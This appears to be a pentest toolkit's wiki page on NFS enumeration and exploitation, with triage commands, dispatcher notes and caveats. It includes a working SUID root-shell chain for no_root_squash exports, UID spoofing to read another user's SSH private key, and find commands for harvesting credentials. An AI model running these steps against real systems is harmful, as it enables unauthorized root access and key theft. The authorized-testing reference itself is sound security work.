---
service: nfs
title: NFS
ports: 2049, 111
aliases: nfs-server, portmapper
---

# NFS — quick wins

**When you see it:** 2049/tcp open (or 111/tcp/portmapper) and `showmount -e H` returns at
least one export — any export reachable from your IP is worth mounting to check permissions.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — clean
> up any dropped binaries after the engagement.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-nfs.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-nfs.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `2049, 111`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nmap`

### Phase catalog

- **1 / discovery** — NFS exposure check
- **2 / enumeration** — Mount/exports checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v18 mock-listener sweep (v0.36.18): MOCK-RAN-NO-CONNECT.
- v19 mock-listener sweep v2 (v0.36.19): MOCK-REACHED-CLEAN.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -sV -p 111,2049 H                                   # confirm portmapper + nfs
showmount -e H                                           # list exports + allowed clients
showmount -a H                                           # who has mounted what
sudo mount -t nfs H:/export /mnt/nfs -o nolock,ro        # mount read-only to inspect
ls -lan /mnt/nfs                                         # note UIDs — numeric only
cat /mnt/nfs/etc/exports 2>/dev/null                     # read server export config if present

# If showmount returns nothing / RPC-not-registered: likely NFSv4-only
# (no MOUNT/rpcbind). The dispatcher hints the root-mount fallback below;
# treat the "NFSv4-only" label as a strong hint rather than a certainty —
# the same error family also fires on firewalled or down services.
sudo mount -t nfs4 -o ro H:/ /mnt/nfs                    # NFSv4 pseudo-root
```

**Decision gate before the SUID path:** `showmount -e` lists export paths and
allowed clients, but it does **not** expose per-export options such as
`no_root_squash` or `rw` on most servers — those live in the server's
`/etc/exports`. The dispatcher's `no_root_squash` grep only fires when the
captured output happens to include the option string (NFSv4 pseudo-root
servers and some NSE variants do, plain `showmount -e` usually doesn't).
Before dropping an SUID binary, confirm **both** `rw` and `no_root_squash`
using an authorized disposable write + numeric-ownership round-trip on a
file you created (not an existing one) — otherwise choose read-only
harvesting or plain UID spoofing.

## Quick wins

### no_root_squash — SUID binary → root shell ✏️
```sh
# attacker side (as root) — requires an export with BOTH rw AND no_root_squash
cat > /tmp/suid.c << 'EOF'
#include <unistd.h>
int main(void){ setuid(0); setgid(0); execl("/bin/bash","bash",NULL); }
EOF
gcc /tmp/suid.c -o /tmp/suid
sudo mount -t nfs H:/export /mnt/nfs -o nolock         # must be rw, not ro
cp /tmp/suid /mnt/nfs/suid
chmod u+s /mnt/nfs/suid

# target side (unprivileged shell already on box)
/export/suid     # → root shell
```
*Why:* this chain requires BOTH `rw` (so the SUID binary can be written to
the share) AND `no_root_squash` (so the server trusts UID 0 from the client
and preserves the SUID bit on execute). A read-only `no_root_squash` export
is a dead end for this path; a read-write `root_squash` export only yields
SUID-as-`nobody`. The dispatcher's `_hints.txt` names this `(rw,no_root_squash)`
requirement explicitly — the `no_root_squash` grep flag alone is not enough
to proceed.

### UID spoofing — read files owned by a specific user
```sh
# find the UID owning sensitive files
ls -lan /mnt/nfs                    # e.g. UID 1001 owns /home/alice

# create a local user with matching UID, then read as that user
sudo useradd -u 1001 nfsghost
sudo su nfsghost -s /bin/sh -c "cat /mnt/nfs/home/alice/.ssh/id_rsa"
```
*Why:* NFS (especially v3) authenticates by UID/GID passed from the client; matching the
UID is enough to read files the server considers owned by that user.

### World-readable export — direct file harvest
```sh
sudo mount -t nfs H:/export /mnt/nfs -o nolock,ro
find /mnt/nfs -name "*.conf" -o -name "*.env" -o -name "id_rsa" 2>/dev/null
```
*Why:* exports with `*(ro)` or `*(rw)` allow any host to mount — harvest configs, SSH keys,
and credentials with no authentication.

### NFSv4-only pseudo-root mount (what the dispatcher suggests)
```sh
sudo mount -t nfs4 -o ro H:/ /mnt/nfs
```
*Why:* when `showmount -e` fails with `RPC: Program not registered`,
`clnt_create`, `Connection refused`, or `no such`, the dispatcher emits a
hint to try this exact command. NFSv4 does not require rpcbind/MOUNT, so
`showmount` can't see its exports — mounting the pseudo-root (`H:/`)
read-only lets you walk what is exported. The hint is a strong guess, not
a certainty: the same RPC error family also fires on firewalled or down
services, so treat an empty pseudo-root mount as "service unreachable or
locked down", not "no exports".

### NFS-version force (last-resort v4-restricted targets)
```sh
sudo mount -t nfs -o vers=3 H:/export /mnt/nfs -o nolock
```
*Why:* some servers restrict v4 ACLs but leave v3 open; v3 also exposes the
UID trust model more directly. Only reach for this when NFSv4 clearly
refuses the paths you need — the dispatcher's own suggestion is the v4
pseudo-root mount above, not a v3 downgrade.

## aranum helpers
- `aranumtoolkit/network/enum-nfs.sh` — dispatcher that produced this finding.
  Running order: (1) per-host `showmount -e <ip>` captured to
  `exports.txt`; dispatcher greps that capture for `no_root_squash` (emits
  **crit**), `no_all_squash` (**hit**), and `insecure` (**hit**) — note it
  does NOT test `all_squash`, and the `rw` option is NOT grepped for even
  though the SUID path needs it. (2) If `showmount` exits non-zero and its
  stderr matches `RPC: Program not registered|clnt_create|Connection refused|no such`,
  emit a hint to try `mount -t nfs4 -o ro $ip:/ /mnt` (NFSv4-only guess).
  (3) Independent of (1)/(2), run one Nmap bundle —
  `--script rpcinfo,nfs-showmount,nfs-ls,nfs-statfs` on ports **111,2049**
  against every target in one invocation. `nfs-ls` is run unconditionally,
  not as a fallback.
- Required helpers: `showmount` (the `nfs-common` / `nfs-utils` package) is
  the primary per-host enumerator and the marker-grep source. It is not
  listed in the auto-synced External tools block below because that block
  reflects only the direct-invocation commands the dispatcher checks with
  `have`; the dispatcher invokes `showmount` directly and assumes it is
  present.
- No standalone exploit helper exists for NFS; manual steps above apply.

When `showmount` returns empty but `rpcinfo` still answers, the dispatcher's fingerprint path identifies the host as likely NFSv4-only rather than treating silence as a dead port — the identified product is still NFS, just the v4 line.


## Gotchas
- `Permission denied` on mount even with a listed export → your source IP may be outside
  the allowed CIDR in `/etc/exports`; confirm with `showmount -e`.
- NFSv4 Kerberos (`sec=krb5`) exports require valid Kerberos tickets — UID spoofing and
  root squash bypass don't apply.
- The auto-synced Capabilities block below lists only `nmap` under External
  tools, but the dispatcher's per-host enumeration + marker grep both
  depend on `showmount` (install `nfs-common` on Debian/Ubuntu or
  `nfs-utils` on RHEL/Fedora). Without it the per-host phase is a no-op
  and only the Nmap bundle runs.
- `all_squash` vs `no_all_squash` semantics (dispatcher only tests the
  second, so read carefully): `all_squash` maps **every** client identity —
  including UID 0 — to the anonymous user (`nobody` / `anonuid`), which
  **defeats** the SUID root-shell path (the dropped binary runs as
  `nobody`, not root) and defeats UID spoofing (the mapped UID is
  overridden). `no_all_squash` is the default when `all_squash` is not set
  and simply means "do not apply the blanket anonymous mapping"; it does
  NOT imply `no_root_squash` — on a `no_all_squash,root_squash` export
  (the common default), UID 0 is still mapped to anonymous but UID 1001
  stays UID 1001, so UID spoofing works and the SUID-root chain does not.
- Stale mount handles: unmount cleanly with `sudo umount -f /mnt/nfs` after the engagement.

## Sources
- HackTricks `nfs-service-pentesting`; Hackviser NFS pentesting;
  PayloadsAllTheThings `linux-privilege-escalation/nfs-no_root_squash-misconfiguration-pe`;
  Tib3rius Pentest-Cheatsheets linux privesc.

An unauthenticated `showmount -e` that returns exports to `*` is a critical finding — the dispatcher tags it as high-value and exploitable because any export open to the world is a direct credential-less read primitive, often with UID-0 squash disabled.

<!-- rev10:capabilities:start -->
<!-- synced from enum-nfs.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--write`

### External tools used

`nmap`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** HONEST-SKIP — no free rootless real implementation of this protocol exists on Docker Hub or in Debian stable, so the v8 sweep does not run `enum-nfs.sh` against a live daemon.

**Why skipped:** The `nfs` dispatcher targets the kernel-level NFS server surface (sunrpc portmapper + MOUNT program + NFSv3/v4). Every free Docker NFS-server image (`itsthenetwork/nfs-server-alpine`, `erichough/nfs-server`) requires `--privileged` and host-kernel `nfsd` module loading, which violates OPSEC §9 invariant (no privileged containers in this sweep). nfs-ganesha images (userspace) were enumerated but none publish a current rootless build.

A HONEST-SKIP row is explicitly **not** a live validation. The dispatcher continues to be covered by unit tests under `aranumtoolkit/tests/` that parse captured real-response fixtures extracted from real engagement evidence. To promote this dispatcher to REAL-DAEMON, we would need a free rootless upstream implementation of the protocol; see the OPSEC §9 and Docker-image hunt log in the v0.36.27 release notes for the alternatives that were evaluated and rejected.

<!-- v8_validation:end -->

